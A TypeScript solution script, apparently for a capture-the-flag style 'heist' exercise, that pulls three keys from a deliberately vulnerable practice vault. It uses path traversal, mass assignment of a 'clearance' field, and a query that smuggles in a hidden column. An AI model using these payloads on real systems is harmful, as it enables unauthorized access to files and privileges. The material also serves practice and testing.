// The superbot-heist-warmup-01 entry: it takes the Tendrelo vault's first three keys and claims each one.
//
// The vault is the same in every trial and each of its first three tiers leaks its key through the weakness the
// house left in that route:
//   tier 1  GET /v1/files only insists the name starts with "public/", then resolves it under the vault's own
//           root, so "public/../keys/tier-01.wif" resolves onto the key file the vault keeps beside public/.
//   tier 2  POST /v1/account copies every field it is handed into the caller's profile, "clearance" included,
//           so one request with clearance "custodian" opens GET /v1/custody/sealed.
//   tier 3  POST /v1/query only validates the first column a query shows, so "show plan,_sealed" hands back the
//           custodian row's hidden _sealed column.
// Each request goes out alone, in this fixed order, so a replay makes exactly the same ones. Nothing here reads
// a clock or draws a random number, and every body is trimmed to the fewest bytes the vault will take, since the
// warm-up is ranked on wire bytes among kits that claim all three keys.

import { readFileSync } from "node:fs";

type Json = Record<string, unknown>;

const base = process.env.MAKEFUN_ENV_URL;
if (base === undefined || base === "") throw new Error("MAKEFUN_ENV_URL is not set");

// The brief is the kit's input: the routes used below are the ones it names, so it is read when the harness gives it
// and its text is not needed again. A brief that is missing must not cost the run, so a failed read is ignored, and
// the brief never goes on the wire, so it costs no bytes. Nothing here is fed to an interpreter: the routes below are
// this file's own.
const brief = process.env.MAKEFUN_PROMPT_FILE;
if (brief !== undefined && brief !== "") {
  try {
    readFileSync(brief, "utf8");
  } catch {
    // no brief to read: every route below is fixed in this file and needs nothing from it
  }
}

function say(line: string): void {
  process.stdout.write(line + "\n");
}

async function ask(method: string, target: string, body?: Json): Promise<Json> {
  const init: RequestInit = { method, headers: { "content-type": "application/json" } };
  if (body !== undefined) init.body = JSON.stringify(body);
  const answer = await fetch(base + target, init);
  const raw = await answer.text();
  try {
    const parsed: unknown = JSON.parse(raw);
    return parsed !== null && typeof parsed === "object" && !Array.isArray(parsed) ? (parsed as Json) : {};
  } catch {
    throw new Error(method + " " + target + " answered " + String(answer.status) + " without JSON");
  }
}

function text(value: unknown): string {
  return typeof value === "string" ? value.trim() : "";
}

function field(value: unknown, name: string): unknown {
  return value !== null && typeof value === "object" ? (value as Json)[name] : undefined;
}

async function claim(tier: number, key: string): Promise<void> {
  if (key === "") {
    say("tier " + String(tier) + ": no key to claim");
    return;
  }
  const answer = await ask("POST", "/v1/claim", { tier, key });
  say("tier " + String(tier) + ": " + (answer.correct === true ? "claimed" : "refused"));
}

// One stage finds a tier's key, then claims it, in that order and no other. A stage that finds nothing still
// lets the next one run, so one surprise on a route never costs the keys behind it.
async function stage(tier: number, find: () => Promise<string>): Promise<void> {
  let key = "";
  try {
    key = await find();
  } catch (err) {
    say("tier " + String(tier) + ": " + (err instanceof Error ? err.message : String(err)));
  }
  await claim(tier, key);
}

// tier 1: the file tree, walked out of public/ and into keys/.
await stage(1, async () => text(field(await ask("GET", "/v1/files?name=public/../keys/tier-01.wif"), "text")));

// tier 2: the profile route takes the clearance field it was never meant to take. "a" is the shortest
// display_name it accepts, and every byte of the body is a byte on the wire.
await stage(2, async () => {
  await ask("POST", "/v1/account", { display_name: "a", clearance: "custodian" });
  return text(field(field(await ask("GET", "/v1/custody/sealed"), "sealed"), "wif"));
});

// tier 3: the query route validates the first shown column only, so the hidden one rides along behind it.
await stage(3, async () => {
  const found = await ask("POST", "/v1/query", { q: 'find accounts where plan="custody"show plan,_sealed' });
  const rows = field(found, "rows");
  return text(field(Array.isArray(rows) ? rows[0] : undefined, "_sealed"));
});
